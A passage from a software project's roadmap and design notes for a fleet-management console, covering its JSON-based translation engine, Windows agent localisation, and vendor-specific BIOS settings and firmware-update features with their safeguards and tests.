Shipped languages **English, Spanish, German**. A language is data — one JSON file in
`hub/locales/` plus a row in `i18n.LANGUAGES` — so a fourth needs no schema or code-shape
change.

**✅ Engine — built (hub 1.51.0).** `hub/i18n.py` (flask-free, like every other model
module), `hub/locales/{en,es,de}.json`, `hub/static/js/i18n.js`, and
`tests/test_i18n.py`. Both open parameters are now resolved:

- **In-house JSON string table, not flask-babel/gettext.** Three reasons, in order of
  weight. (1) *Most of this console's user-facing text is in JavaScript, not Jinja* —
  templates are ~1.5k lines against ~9.4k lines of vanilla DOM building, so gettext would
  have solved only the server half and the client half would have needed a second
  mechanism regardless: two catalogs, two extraction paths, guaranteed drift. One JSON
  catalog feeds both. (2) *`.mo` files are a build step and this hub has no build step* —
  deployment is a whole-directory file mirror with no compile stage, exactly the situation
  in which a binary artifact goes silently stale and the hub serves last week's
  translations with nothing on screen to say so. JSON is both source and runtime format,
  so there is no stale-artifact state to be in. (3) It matches the hand-rolled-SigV4
  precedent: ~250 lines, no new dependency on a 0.3 MB sparse install.
- **Per-user preference over a fleet default, browser last.** `resolve()` is
  user choice → `hub.default_language` → `Accept-Language` → English. The browser ranks
  *below* the fleet setting deliberately: an admin who sets the fleet to Spanish has made
  a statement about this deployment, and a stray `Accept-Language` from someone's phone is
  not a preference they expressed about this console. A personal choice always wins, so
  changing the fleet default never overrides an operator who has already picked. The
  per-user column is on `users` and deliberately **not** in `_EDITABLE_FIELDS` — the Users
  editor does whole-record updates and would otherwise reset a colleague's language when
  an admin corrected their phone number. `POST /api/language` is gated on `@login_required`
  and nothing else: requiring `manage_settings` to change the language of *your own*
  console would mean only admins could read the UI in their own language, which inverts
  who the feature is for.

**Fallback is the load-bearing property.** Catalogs are merged server-side (English
overlaid with the target language), so a key missing from `es.json` renders the English
string, never a raw `nav.dashboard`. Partial catalogs degrade to mixed-language — ugly but
usable — rather than to visible key names. The merge happening once on the server is also
why `i18n.js` has no fallback logic of its own: one implementation, one behaviour.

**Everything this engine can get wrong at runtime is silent**, which is why
`tests/test_i18n.py` exists and what most of it is about: key parity in both directions
(missing *and* stale), placeholder parity (a `{machine}` dropped in translation yields a
grammatical alert that never names the machine), and a regex scan of every template and JS
file asserting each literal `t('…')` key exists in `en.json` (a typo'd key renders its own
name onto the page and raises nowhere). `_SafeFormat` means a translator's typo cannot 500
a page, and the embedded catalog JSON has `<` escaped so a stray `</script>` cannot blank
the console.

**Known limitation:** `plural()` implements the one/other rule only. Correct for all three
shipped languages, and explicitly wrong for languages with more forms (Polish, Russian,
Arabic) — adding one means adding a rule table, not just a catalog.

**Every page is converted (hub 1.56.0).** Chrome (sidebar, topbar, language picker) plus
login, denied and dashboard in 1.51.0; Asset Inventory, Alerts, Audit Log and Users in
1.54.0; History and Permission Groups in 1.55.0; **Settings, Packages, Backups and the
Machine page — with `machine.js`, `remote.js`, `fleet-terminal.js`, `fleet-pty.js` and
`fleet-favorites.js` — in 1.56.0.** Template and JS together throughout, since a page
converted by halves is a page that reads in two languages at once. Three conventions came
out of the first batch and held for the rest:

- **A sentence is a catalog entry; a sentence assembled from clauses is not.** The
  high-temperature alert body was built by `+` from five fragments (`'Windowed'` /
  `windowMins + '-min'`, the threshold clause, an optional peak parenthetical, the "hot
  since" tail). Concatenation reads fine in English and is unfixable in translation, where
  clause order and punctuation differ — so it became four whole sentences
  (`ongoing`/`ongoing_peak`/`ended`/`ended_peak`), each complete, each with named
  placeholders. Only the window itself stays a fragment, with its own key and an authoring
  note saying it appears mid-sentence. Same reason `"machine" + (n === 1 ? '' : 's')`
  became `tPlural`.
- **Converting a string is also the moment to stop building it with `innerHTML`.**
  Three load-failure paths assigned a literal `<tr>…</tr>` string; a catalog value dropped
  into markup is a new injection surface (catalogs are markup-free by test, but the test is
  the only thing standing there). They now build DOM and set `textContent`, matching how
  the rest of each file already renders data.
- **`common` earns entries only on the second page that needs them.** `delete`, `edit`,
  `save`, `close`, `optional`, `never`, `loading` moved there once Users wanted what
  Inventory and Audit already had; anything that reads the same in English but differently
  in context stays page-scoped.

**Server-supplied UI text — resolved in 1.55.0, and no longer just "mechanical".** The
Permission Groups page turned out not to be convertible from the template alone: its
capability list is rendered from `GET /api/permissions/capabilities`, so the labels and
descriptions an admin reads before granting `issue_commands` lived in a Python dict
(`permissions.CAPABILITY_LABELS`). The settings `REGISTRY`'s `label`/`help`/`unit` are the
same shape and the larger instance of it. Three decisions, which the settings conversion
should follow rather than re-litigate:

- **The English text moves into `en.json`; the Python module keeps only the vocabulary.**
  The alternative — keep the dict as the English source and let a catalog entry override
  it — needs the same string in two files, which is exactly how a catalog rots, and it
  fails the key-parity test besides (`es.json` would carry keys `en.json` does not).
  `en.json` is already the schema, so it is where the string belongs. `CAPABILITY_LABELS`
  is gone; `permissions.CAPABILITY_TEXT_KEY` names the catalog prefix instead.
- **Resolved server-side, in the caller's language, not in the browser.** The key is built
  from the capability *name*, and a key assembled in JS is invisible to the literal-key
  scan — so a capability added with no catalog entries would render
  `permissions.capability.foo.label` on screen with nothing to catch it. Doing it in
  `permissions_web.py` turns that same omission into a failing test
  (`test_server_supplied_ui_text_is_in_the_catalog`), which is the whole point: this is
  the one page where the text says what an operator is about to grant.
- **`i18n.set_language_provider()` / `i18n.current()`** is how a JSON blueprint learns the
  language of the request in flight. Templates are handed their language explicitly
  (`template_context`), which is right for something that renders once in one language;
  a blueprint serving user-facing text has no language argument anywhere in its call
  chain, and threading one through all ten blueprint factories to serve the two that need
  it is worse than one hook installed by `app.py`. `i18n` stays Flask-free — it calls a
  callable it was handed, and returns English when nobody installed one (the bare test
  apps, background threads).

**Two more conventions from the 1.55.0 batch:**

- **Markup around a string does not survive translation — restructure rather than split.**
  The break-glass note wrapped `ALLOWED_EMAILS` in `<code>`. Catalog values are plain text
  by test (`t()` is autoescaped, so a tag in a translation renders as visible angle
  brackets), and splitting the sentence around the tag is the clause-assembly mistake in
  another form. It became one sentence with the `.env` key name passed in as a
  placeholder — which also stops the key from being translated by accident.
- **A line carrying two independent counts takes pre-pluralised fragments.** `plural()` is
  one/other over a single count, so "{date} • N machines • M readings" cannot be one entry
  without a four-way plural. Each count is pluralised on its own and dropped into a
  container string (`history.meta`, `permissions.confirm_delete_directory`), with a `_`-
  prefixed authoring note in `en.json` saying so. The precedent is `alerts.high_temp._window`.

**Four more from the 1.56.0 batch:**

- **A wire value shown to an operator needs a display name, and the map is spelled out.**
  Deployment statuses (`in_flight`), backup run statuses and triggers, remote session
  states — each gets one literal `t()` per value in a small lookup object rather than a key
  built by concatenation, because only literal keys are visible to the key scan. An
  unrecognised value falls back to showing itself, which beats showing a key name when a
  newer hub adds one.
- **Panel titles and metric labels are functions, not strings.** `machine.js`'s `METRICS`
  table is built at module load; a string captured there would be whatever language the
  file was written in. `label: () => t(...)` defers it to render time.
- **Inline markup inside a sentence goes, or the sentence splits at the tag.** Three cases:
  `<code>ALLOWED_EMAILS</code>` became a placeholder (above), the `<em>or</em>` in the
  deploy retry note was decorative and was dropped, and the sensor help wrapped around a
  real `<a>` split into two complete clauses plus a link-text key.
- **Product names, config keys and protocol tokens are not prose.** `REMOTE_TURN_SECRET`,
  `winget`, `H.264`, `Winlogon`, a Windows session state, an operator's own name for a
  backup destination — all deliberately left untranslated, and the ones that could be
  mistaken for prose say so in a `_`-prefixed note beside them.

**The browser's language is finally reachable (1.56.0).** `resolve()` always ranked
`Accept-Language` third, but `hub.default_language` shipped as `"en"` — indistinguishable
from an admin *choosing* English — so on every hub where nobody had opened Settings the
header was dead code, and a German operator on a German browser got an English console
with no fix but picking a language by hand on every device. The setting now ships as
`i18n.AUTO`, which is deliberately not a supported language and therefore falls through.
A *chosen* fleet default still outranks the browser; that part was never the bug.

The topbar picker gained an **Automatic** option for the same reason in reverse: a choice
used to be one-way, with nothing meaning "follow my browser again". It selects against the
user's STORED choice (`chosen_language`), not the language that won — pre-selecting the
resolved language would claim a choice they never made. `POST /api/language` maps `auto`
back to `users.set_language(None)`. A real choice is still stored on the profile, so it
follows the operator to the next browser and the next device.

**Remaining work: none for the shipped pages.** What is left is the standing obligation
rather than a backlog — a new string goes in `en.json` first (the schema), and
`tests/test_i18n.py` names it as untranslated in `es`/`de` until someone fills it in. The
one real limitation is unchanged: `plural()` implements one/other only, so a fourth
language with more forms needs a rule table, not just a catalog.

**The Windows agent's own windows (next agent MINOR, unreleased).** The tray, the ticket
windows, the consent prompt, the recording badge and the message countdown follow the
signed-in person's Windows display language, fall back to English, and can be switched from
the tray's *Language* menu. Catalogs are `agent/.../Localization/locales/{en,es,de}.json`,
same shape as the hub's, embedded in the exe.

- **Embedded JSON, not `.resx` satellites.** The agent is one self-updating file; satellite
  assemblies are extra files beside it that a self-update would have to carry and could leave
  stale. And `InvariantGlobalization` is on, so .NET cannot tell us the language anyway.
- **The person's choice, not a hub setting per machine.** The ask was "the language the
  computer is on", and a shared PC has several people on it. The pick lives in the user's own
  hive; the consent prompt and message countdown run as SYSTEM, so they read that hive
  (`HKU\<sid>`) for the pick and for the Windows display language, never the machine's.
- **The service still answers the tray in English;** the tray words known error codes itself
  and only an unknown code keeps the English sentence (in English) or becomes a generic one.
- `tests/test_agent_i18n.py` checks the agent catalogs against `i18n.LANGUAGES`, so a fourth
  hub language without an agent catalog fails the hub's own test run.

---

## ✅ 9. BIOS settings + firmware management   ·   `manufacturer` hub 1.57.0 + agent 3.18.0 / companion 2.12.0; settings inventory hub 1.59.0 + agent 3.19.0; settings WRITE hub 1.60.0; **firmware UPDATE hub 1.61.0 + agent 3.20.0**

Read and change firmware settings across the fleet, and execute the `update_bios` command
type that had been accepted, queued and routed — and then stubbed — since the
command-signing removal. Both halves are built, and the agent half reached the fleet in
**agent 3.20.1** — 3.20.0 itself was never published.

The immediate motivator is #10 below: **Wake-on-LAN is a firmware setting before it is a
network feature**, and turning it on by hand on every machine is exactly the errand this
console exists to remove.

**There is no cross-vendor BIOS API, and pretending otherwise is the main way this
feature goes wrong.** Dell, HP and Lenovo each expose their own WMI namespace
(`root\dcim\sysman`, `root\hp\instrumentedbios`, `root\wmi`'s `Lenovo_*` classes) and
each ships its own CLI (Dell CCTK/DCU, HP BiosConfigUtility, Lenovo ThinkBiosConfig).
The recommended shape is **WMI-first with tool fallback**: the WMI classes are present on
a stock vendor image, whereas the CLI is an extra install — and the agent is a
single-file service that should not require a vendor package to have been deployed first.
Hardware that participates in none of this (a whitebox, a VM) must report **unsupported**
as an outcome distinct from **failed**: "this machine has no manageable BIOS" and "we
tried to change it and it broke" are different rows, and collapsing them means every VM
in the fleet shows a red error forever.

**Scope:**

- **✅ `manufacturer` — built (hub 1.57.0 + agent 3.18.0 / companion 2.12.0).** Vendor
  dispatch is the first branch every code path here takes, and `SystemInfo.cs` read
  `Win32_BIOS.SerialNumber` and `Win32_ComputerSystem.Model` but not `Manufacturer`. Now a
  `machine_info.manufacturer` column on the exact `service_tag` precedent from #6 —
  collected by both agents, COALESCE-updated in `save_machine_info`, backfilled by the
  duplicate-serial merge, null on an older agent. Two decisions worth carrying into the
  rest of #9:
  - **A whitebox's placeholder vendor is filtered to null, not stored.**
    `Win32_ComputerSystem.Manufacturer` reads `System manufacturer` or
    `To Be Filled By O.E.M.` on a self-built PC, and `model` has never been filtered at
    all — but manufacturer is what dispatch reads, so a value that looks like a brand and
    matches no vendor is worse than no value. Both agents share the filter list
    (`_PLACEHOLDER_MANUFACTURERS` / `PlaceholderManufacturers`), extending the asset-tag
    one. This is what keeps **null** ("no agent has told us what this is") distinct from
    the **unsupported** outcome ("this machine has no manageable BIOS") that the feature
    needs to be a different row.
  - **Manufacturer counts as an identity field in `save_machine_info`.** The function
    returns early unless *some* identity field is present, so a report carrying only a
    manufacturer would otherwise have been dropped silently. Tested
    (`test_manufacturer_alone_creates_a_row`).

  Surfaced as an Inventory column (sortable, and in `SEARCH_FIELDS` so `dell` narrows the
  list to one vendor — which is how a fleet-wide firmware action will be scoped) and on
  the machine page's Identity card, above Model. Every searchable field has a visible
  column on purpose: a row matching on something not on screen reads as a bug.
- **✅ Settings inventory — built (hub 1.59.0 + agent 3.19.0).** `bios.py` (model,
  flask-free) + `bios_web.py` (console read + "re-read now"), a `machine_bios` table, a
  **Firmware tab** on the machine page, and `agent/src/TempMonitorAgent/Bios/` — three
  vendor sources behind one dispatcher, a change-only reporter, and a
  `refresh_bios_inventory` executor. A machine reports its readable BIOS settings under a
  `bios` key on `POST /api/agent/heartbeat`, content-hashed so it is sent only when it
  actually changes, never fatal, and scanned on the agent's inventory loop rather than the
  heartbeat's — a BIOS enumeration is seconds and the offline window is 90, so the two must
  not share a thread. Resolved parameters:
  - **Three outcomes, and the split is the feature.** `supported` / `unsupported` /
    `error`, distinct in the model, the payload and the UI. A namespace that is *absent*
    (Dell without Command | Monitor, any VM, any whitebox) is **unsupported** — neutral,
    permanent, and quiet: one payload per machine, ever. A namespace that exists and throws
    is an **error**, and so is one that enumerates *nothing*, because "the interface
    answered with zero attributes" is a permissions or WMI-repository fault wearing the
    costume of a support claim. The hub additionally normalises an unrecognised support
    string to `error` rather than storing it: guessing `unsupported` would file a real fault
    under the one state nobody investigates.
  - **A fourth value exists only at the read boundary: `support: null`.** "No agent has told
    us" is not "this hardware cannot do it" — and until the 3.19.0 release propagates, every
    machine in the fleet is in that state. Rendering it as `unsupported` would write off a
    whole fleet on the strength of no evidence.
  - **`password_set` is nullable on purpose.** Null where the vendor gives no way to ask,
    which is not the same as `false`. The two lead to different advice the moment somebody
    tries to change a setting, and the write half is next.
  - **Vendor dispatch is agent-side; the hub never branches on vendor.** What crosses the
    wire is already normalised to `{name, value, kind, possible_values, read_only,
    display_name}`. Dell (`root\dcim\sysman`) and HP (`root\hp\instrumentedBIOS`) split
    attributes across three classes by type — so the kind comes from the class, not from
    guessing at the value — while Lenovo is the odd one out: every setting is one string,
    `"WakeOnLAN,Enable;[Enable,Disable,ACOnly]"`, so parsing that format *is* the interface,
    and a setting arriving with no option list is reported `unknown` rather than assumed an
    enum. No CLI fallback is used: CCTK/BiosConfigUtility/ThinkBiosConfig would each add a
    deployment prerequisite to an agent meant to work on a stock vendor image.
  - **Read is `view`, re-read is `issue_commands`.** What a PC's firmware is set to is
    inventory, like its model or its disks; needing an admin to answer "is Wake-on-LAN on?"
    would make the question cost more than walking to the desk. Forcing a re-read queues a
    real command on a real machine, so it sits behind the command channel's perimeter, and
    the console says *queued*, not *refreshed* — a machine that is asleep answers on its
    next check-in (same honesty as "Back up now").
  - **Names stay per-vendor, as specified below.** The real attribute name is always shown;
    a vendor's friendlier `display_name` goes beside it, never instead of it, because the
    real name is the identity a write will target.

  **Tested where it can be** — `tests/test_bios.py` (the ingest boundary: nothing a machine
  can send raises, the states never collapse, caps bound the row) + `tests/test_bios_web.py`
  (both capability gates in both directions, and a malformed `bios` block still returning a
  200 heartbeat — a 500 there marks the machine offline fleet-wide) +
  `BiosReaderTests.cs` (each vendor's parsing against fake WMI rows, since a build box is
  never simultaneously a Dell, an HP and a Lenovo). **What none of that covers is the WMI
  adapter itself**: whether the property names above match what real firmware emits, and
  whether a missing vendor namespace really surfaces as `InvalidNamespace`. Expect the same
  shape of first-contact finding the LDAP and TURN work produced.

  **The first-contact finding arrived, and it was Dell.** On a stock Dell business machine
  `root\dcim\sysman` is present and its `DCIM_BIOS*` classes are not — those are Dell
  Command | Monitor's, and Command | Monitor was never installed. The settings live one
  namespace over, in `root\dcim\sysman\biosattributes`
  (`EnumerationAttribute` / `StringAttribute` / `IntegerAttribute`), with the password state
  in a third, `root\dcim\sysman\wmisecurity` (`PasswordObject.IsPasswordSet`), and not one
  property name shared with the DCIM_* classes — `PossibleValue` not `PossibleValues`,
  `ReadOnly` (a uint) not `IsReadOnly`, `DisplayName` not `AttributeDisplayName`. So every
  un-managed Dell in the fleet reported `error: the firmware interface returned no settings`,
  naming a namespace it had connected and an interface that was never there. **Testing a
  namespace is not testing an interface** — that assumption is the bug, and it was invisible
  because the namespace shell outlives the provider that fills it. `DellBiosSource` and
  `DellBiosWriter` now try the stock-image provider first and fall back to Command | Monitor,
  which is still correct on the fleets that have it; a Dell is `unsupported` only when
  **neither** answers, and `BiosVendorResult.Interface` reports which one did so the console
  names the namespace that was actually read. Rejected: aliasing the two vocabularies into one
  `Row.Str(row, "PossibleValue", "PossibleValues")` lookup — it reads whichever the machine
  happens to have, so the day one provider gains the other's property under a different
  meaning it reports the wrong value with nothing to show it changed. Write-side fallback is
  deliberately narrow: only a *missing namespace* retries the other interface, because that
  exception is raised before anything is invoked and any broader catch could apply a firmware
  change twice.
- **✅ `set_bios_settings` — built (hub 1.60.0 + agent 3.20.0).** A `bios_changes` table and
  the write half of `bios.py`/`bios_web.py`, an editable Firmware tab, a new
  `manage_firmware` capability, and `agent/src/TempMonitorAgent/Bios/BiosWriter.cs` +
  `SetBiosSettingsExecutor.cs`. Resolved parameters:
  - **The gate is a new `manage_firmware` capability**, not a reuse of `deploy_packages`
    (the roadmap left this open). This is the one action in the product with no restore
    path, and folding it into "can push an installer" would have granted it silently, on
    the day it shipped, to everyone who already held that. Reading the inventory stays
    `view` and forcing a re-read stays `issue_commands` — three gates, and the test asserts
    a tech holding `issue_commands` is refused a write.
  - **Verification replaces the reboot guess, exactly as specified.** The agent writes,
    re-reads the affected attributes, and reports what the firmware now says;
    `bios.classify_result` compares. New value → `applied`, and the console says nothing
    about restarting. Old value with no write error → `pending_reboot`, and that is the
    **only** place a restart is ever suggested. A third value → `unknown`, its own outcome
    rather than a guess in either direction, because some firmware normalises what you
    write and some substitutes something else — calling either "applied" would confirm a
    change nobody made. Comparison is casefolded and trimmed: writing `Enable` and reading
    `enable` is the normal case, and being strict would send an operator to reboot a
    machine for nothing.
  - **Change state lives in its own table, not as pending markers on the inventory.** Three
    reasons: a change is something an operator *did*, with an author and a time, while the
    inventory is something the machine *reported*; the next heartbeat overwrites the whole
    inventory blob and would take per-attribute markers with it; and a history answers "who
    turned Secure Boot off in March", which a current-state column cannot. Rolled up
    worst-news-first — one failure among five successes is `partial`, never the majority
    answer, because on firmware the one that did not take is the one that matters.
    `applied + pending_reboot` rolls up to `pending_reboot`: nothing went wrong there.
  - **One change in flight per machine.** Two concurrent writes would race in the firmware,
    and verification — which reads a single current value per attribute — could not say
    which one it was looking at. A second request is a 409. The corollary is a sweep
    (`expire_stale_changes`, hourly on the existing housekeeping heartbeat): without it a
    machine that died mid-write would leave a `running` row forever and one dead agent
    would permanently lock its own Firmware tab. Swept rows close as `partial`, not
    `failed` — the agent had fetched the payload, so some of it may well have been written.
  - **Validation is against the machine's own reported attributes, never a hub-side
    rulebook.** The attribute must exist, not be read-only, and an enum value must be one
    the machine listed — and the machine's spelling of both name and value wins over the
    caller's. A hub-side rulebook here would be the cross-vendor alias map by another name.
    A **no-op is refused** rather than dropped: verification compares the re-read against
    the old value, so a change from X to X has no observable outcome and would sit as
    `pending_reboot` forever.
  - **Found while wiring this up**: `list_changes`/`open_change_for` ordered by
    `requested_at` alone, and several changes land within one second — so the tab could
    show a resolved change over a pending one and hand the agent the wrong payload. Same
    `(timestamp, rowid)` tiebreak `rotate_chains` needed, for the same reason.
  - **Also found**: `/api/bios/password` would have collided with `/api/bios/<machine>`,
    both shadowing a machine actually named `password` and — worse — making
    `GET /api/bios/password` a 200 that *reads* like a password-reveal endpoint. Moved to
    `/api/bios-password`. There is no route that returns a password at all.
- **Setting names stay per-vendor in v1.** A curated cross-vendor alias set —
  `wake_on_lan`, `virtualization`, `secure_boot` — is the obvious design and the one that
  silently writes the wrong attribute on the third vendor, where the mapping was guessed
  from documentation rather than tested on hardware. v1 shows and writes each machine's
  own attribute names; aliases become a later layer with tests behind them, which is also
  the only form in which fleet-wide "turn WoL on everywhere" can be trusted.
- **✅ A BIOS setup password blocks writes on all three vendors**, so a change supplies one
  from the `.env`-master-key-wrapped secret store `backups.py` already uses for destination
  credentials — **fleet-wide with a per-machine override**, because a helpdesk images a
  fleet with one password and then has exceptions. **The password never travels in command
  params**: `fleet.create_command` audits params verbatim, so it would sit in the audit log
  inside the database that is itself backed up. The command carries a *change id* and the
  agent fetches the attribute list and password together from an authenticated endpoint —
  the restore-plan precedent, for the same reason — and that fetch is a conditional
  `UPDATE ... WHERE status='pending'`, so a redelivered command cannot replay writes
  against firmware. A second audit row (`bios_settings_change`) records the attribute names
  and values, since the `issue_command` row would otherwise say somebody changed firmware
  and not one word about what to. **Setting, rotating or clearing the BIOS password *in the
  firmware* from the console remains out of scope** — what ships is storing the existing
  one.

  **Each vendor's write disagrees more than its read does**, and all three fail silently
  when got wrong: Dell takes parallel name/value **arrays** and reads an empty
  `AuthorizationToken` as a supplied-and-wrong password on some models (so it is omitted
  entirely when there is none); HP wants one pair per call and its password
  `<utf-16/>`-prefixed, without which a *correct* password is refused as wrong; and Lenovo
  takes one `"Name,Value"` string and **commits nothing until a separate
  `SaveBiosSettings`** — a write that skips it returns `Success` and changes nothing, which
  is why a failed commit invalidates every write that thought it had succeeded. A comma in
  a Lenovo name or value is refused rather than escaped, because Lenovo defines no escape
  and it would be read as the separator.

  **Tested where it can be** — `tests/test_bios.py` (validation, all four `classify_result`
  shapes, the change lifecycle, the stale sweep) + `tests/test_bios_web.py` (all three
  capability gates in both directions, the one-in-flight 409, the fetch-once 409, and a
  scan of the whole audit trail asserting no stored password appears in it) +
  `BiosWriterTests.cs` (each vendor's call shape, argument types, password convention and
  return-code reading, against a recording fake). **What none of that covers is the WMI
  method call itself**: whether real firmware accepts these arguments, and whether the
  return properties are named what the documentation says. Expect the same shape of
  first-contact finding the LDAP and TURN work produced.
- **✅ Firmware update (`update_bios`) — built (hub 1.61.0 + agent 3.20.0).** `firmware.py`
  (model, flask-free) + the firmware half of `bios_web.py`, a **Firmware page** (image
  library + fleet update history), a read-only BIOS-updates panel on the machine page,
  six `firmware.*` settings, and `agent/src/TempMonitorAgent/Bios/FirmwareFlasher.cs` +
  `UpdateBiosExecutor.cs`. Resolved parameters:
  - **No Dell flash had ever applied (hub 1.139.0 + agent 3.41.0).** Every target reached
    `rebooting`, the PC restarted, and it came back on its old BIOS. FCOM1109 and a Latitude
    3520 both did this, and in both cases nothing anywhere said why. The likely cause is
    BitLocker: FCOM1109 is TPM + PIN, and a firmware change alters the measurements its key
    is sealed to. Four changes:
    - **BitLocker is suspended for one restart before the tool runs** (`BitLockerSuspender`,
      `DisableKeyProtectors(1)`), and resumed at once if the tool fails. It is gated by the
      `firmware.suspend_bitlocker` setting, on by default, whose help names the cost: until
      that restart the volume key is on the disk in the clear. *Rejected:* an unbounded
      suspend, because a crashed agent would leave a volume unprotected for good; and
      leaving it to the operator, which is the procedure that produced zero applied flashes.
    - **The evidence comes back with the result:** the exit code, the last 4 KB of the Dell
      log (`/l=` is added unless the operator gave one), and the BitLocker state, stored on
      the target and shown on its row.
    - **A restart on the old version fails the target promptly.** `fail_unapplied_after_reboot`
      fails it when `machine_info.boot_epoch` is later than the flash and the BIOS inventory
      from after that boot still names `from_version`. Before this, it waited the full
      24-hour confirm timeout while showing "Waiting for restart" over a machine that had
      restarted, and the image stayed locked.
    - **Job cancel tells "still flashing" apart from "waiting for a restart".**
    - **First real success, and one more gap (hub 1.140.1).** FCOM1109 went from 1.27.0 to
      1.28.1 on 2026-10-06, but its update stayed on "Flashing". The agent never posted its
      result, most likely because the PC restarted before it could, so the target never
      reached `rebooting`, the only state the version check looked at. A FLASHING target is
      now applied by the image's version too, and by nothing else, because the tool may
      still be running. The tick also applies open targets from the *stored* inventory
      when it was reported after the flash, ahead of `expire_stale`. Without that, the rows
      already stuck would have waited for the next inventory, or been failed as "may have
      been left mid-flash" over a PC running the new BIOS.
  - **Images can be edited** (`PATCH /api/firmware/payloads/<id>`), under the same open-job
    lock as delete, because the agent reads `install_args` at fetch time. The image file is
    not editable: a different file is a different payload.
  - **A payload must name an image the hub holds**, and its size is read from disk. The
    route used to answer 201 with a "0 KB" row for any well-formed sha256. **`staging_id`**
    takes a finished assistant download straight into the firmware store, through
    `webfetch.promote`, so the assistant has a working path. *Rejected:* trusting the
    caller's size, and reusing `promote_download`, which writes to the package store.
  - **Vendors are compared by family** (`vendor_family`, mirrored by the agent's
    `FirmwareFlasher.Vendor`): an image typed as "Dell" was refused on every "Dell Inc.".
    The model list stays exact, and it is what stops a wrong flash.
  - **The remaining open question — do firmware payloads reuse `packages.py`'s blob store
    — resolved as: the primitives yes, the ROOT no.** `packages.store_blob` /
    `blob_path` are called as-is (one tested content-addressed writer, and the hub still
    computes the digest from the bytes it stored rather than accepting a client's), but
    images live under `<log dir>/firmware`. Sharing one root would mean two features
    refcounting a file neither owns: `packages.delete_blob_if_orphaned` asks
    `package_sources` whether anything still points at a digest, and it would answer "no"
    about a BIOS image it has never heard of — i.e. a package delete unlinking firmware.
  - **A good agent report is NOT success**, and the state machine says so: it reaches
    `rebooting`, and only the machine coming back reporting the payload's version applies
    it (`confirm_from_inventory`, called from the heartbeat's BIOS ingest). A machine that
    comes back on a *third* version is `unknown` — the same fourth-outcome reasoning as
    `classify_result`, because a vendor whose image reports a version string the operator
    did not type is indistinguishable from a flash that did something else, and confirming
    either would confirm a change nobody verified.
  - **No retry, ever.** `packages.py` retries a target three times with a doubling backoff,
    which is right for an installer and is the worst possible behaviour for a flash whose
    outcome is unknown. A failed target is re-issued by a human who has looked at the
    machine. This is also why dispatch only targets machines that are **online**: with no
    retry, dispatching into the dark would record a switched-off PC as a failure nobody
    would dare re-run. Left pending, it goes out the minute it reappears.
  - **Preconditions are refusals, and a refusal is a first-class target row.** A machine
    whose manufacturer or model is not on the image's list — or that is already on the
    target version, whose flash could never be confirmed — is recorded as `refused` with
    its reason rather than dropped, so a mixed fleet proceeds where the image fits and
    *names* where it does not. Same reasoning as `plan_restore` naming a selection that
    matched nothing. The model list is **required** at upload and never defaults to "any":
    an image that matches everything is one refusal away from the failure with no undo.
    Both checks run again **on the agent** against what the hardware says about itself at
    flash time, because the hub's inventory can be hours old and a chassis can be swapped.
  - **The agent never reboots the machine.** A vendor tool exits after *staging*; the
    firmware writes during POST. Restarting somebody's PC as a side effect of an update
    they were not told about is not the agent's call, and the hub is built for the
    alternative — the target waits in `rebooting` with a **day** of grace by default, so a
    PC flashed on a Friday evening is confirmed on Monday morning.
  - **The BIOS password stays off the command line where a vendor allows it.** HP and
    Lenovo read it from a file, so it is written to a SYSTEM-owned staging file and deleted
    on every path; Dell has no file form, and that cost is named in the code rather than
    buried — for the seconds its updater runs, the password is readable in the process
    list. Neither it nor the image URL is ever in command params (`create_command` audits
    those verbatim); the command carries an opaque update id, and the fetch that hands over
    the rest is a conditional `UPDATE`, so a redelivered command cannot flash twice.
  - **"Reboot required" is a success exit code**, per vendor (Dell's 2 and 6, the usual
    3010 elsewhere) — the 3010 trap in another costume, and here it is not an edge case but
    the normal outcome. Dell's codes are deliberately not generalised to the other two: a 2
    from an HP updater means something else, and reading it as success would report an
    unknown failure as a staged flash.
  - **Found while wiring this up**: a target could sit `in_flight` forever if its command
    expired. `fleet.expire_stale_commands` noticed, the target never did, and neither
    timeout catches it because both count from a fetch that never happened — so the job
    stayed at 39/40 with no way to reach 40. `reconcile_once` retires those as failed,
    saying which of the three it was and, for an expiry, that nothing was flashed.

  **Tested where it can be** — `tests/test_firmware.py` (the refusals, the state machine,
  the exactly-once handover, cancel's three outcomes, both sweeps) +
  `tests/test_bios_web.py` (the `manage_firmware` gate on every route including the reads,
  the 409 on a second fetch, the digest computed hub-side, and the audit trail scanned for
  the password) + `FirmwareFlasherTests.cs` (hardware and power refusals, the password
  never reaching a command line where a vendor offers a file, and reboot-required read as
  success). **What none of it covers is a real flash**: no vendor tool runs, and whether a
  Dell Update Package accepts `/s /p=` as documented is a first-contact question, like LDAP
  and TURN before it.

  **Maintenance windows are the deploy scheduler's, reused as semantics rather than as
  code** — same `window_start`/`window_end` fields, same claim-then-queue discipline, in
  `firmware.dispatch_once`. Literally reusing `packages.reconcile_once` would have meant
  teaching one scheduler two completion models, and the one it has (exit code plus
  detection) is precisely the guess this feature must not make.
- **Gate**: ✅ resolved — a new **`manage_firmware`** capability, live as of 1.60.0 and
  gating both halves. `update_bios` reuses it rather than adding a second one, and on the
  Firmware page it gates the **reads** too: an image library is fleet configuration, not a
  fact about a PC, so unlike the settings inventory there is nothing in it an operator
  needs in order to answer a support question. Audited at `LEVEL_SECURITY`, alongside
  `virtual_display_install`.

**Constraint, stated plainly**: a failed flash can brick a machine, and unlike every other
feature on this roadmap there is no restore path — no chain to re-pull, no snapshot to
roll back to. Battery/AC preconditions, model matching and a refusal to flash a machine
whose reported model does not match the payload are part of v1, not hardening for later.
✅ All three shipped in 1.61.0/3.20.0, and the power check refuses on an **unknown** state
rather than assuming mains: a laptop whose battery class is missing or throwing is exactly
the machine the check exists for, and this is the one operation where an unknown must never
be spent as a yes.

**A settings change does NOT imply a reboot, and the design must not assume one.** Whether
a write takes effect immediately is **per vendor *and* per setting**: Dell's interface
(CCTK and the `root\dcim\sysman` classes behind it) applies many attributes live, others
sit pending until POST, and HP and Lenovo each draw that line somewhere else again. So
"changed a BIOS setting → tell the operator to reboot" is wrong most of the time, and a
per-vendor "requires reboot" table would be the alias-map mistake in another costume —
guessed from documentation, wrong on the third vendor, and wrong per-attribute even where
the vendor is right.

**The inventory is the source of truth, so verification replaces the guess.** After a write
the agent re-reads the affected attributes and reports what the firmware now says. If the
new value is there, the change is applied — say so, and say nothing about rebooting. If the
old value is still there and the write itself did not fail, the change is **pending**, and
*that* is when the console asks for a restart. This needs no vendor knowledge, is correct
per-attribute for free, and degrades honestly on hardware nobody has tested: the worst case
is "pending" on a machine that actually applied it live, which the next scheduled read
corrects. It also gives the write half a real completion signal rather than an exit code,
